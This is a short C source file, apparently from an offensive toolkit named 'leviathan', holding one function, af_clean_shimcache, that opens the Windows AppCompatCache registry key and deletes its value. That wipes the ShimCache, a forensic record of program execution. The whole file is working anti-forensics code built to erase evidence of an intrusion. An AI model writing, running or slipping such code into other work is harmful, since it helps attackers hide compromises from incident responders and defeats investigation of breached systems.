#include "../include/leviathan.h"
void af_clean_shimcache(void){HKEY hk;if(RegOpenKeyExA(HKEY_LOCAL_MACHINE,"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache",0,KEY_SET_VALUE,&hk)==0){RegDeleteValueA(hk,"AppCompatCache");RegCloseKey(hk);}}
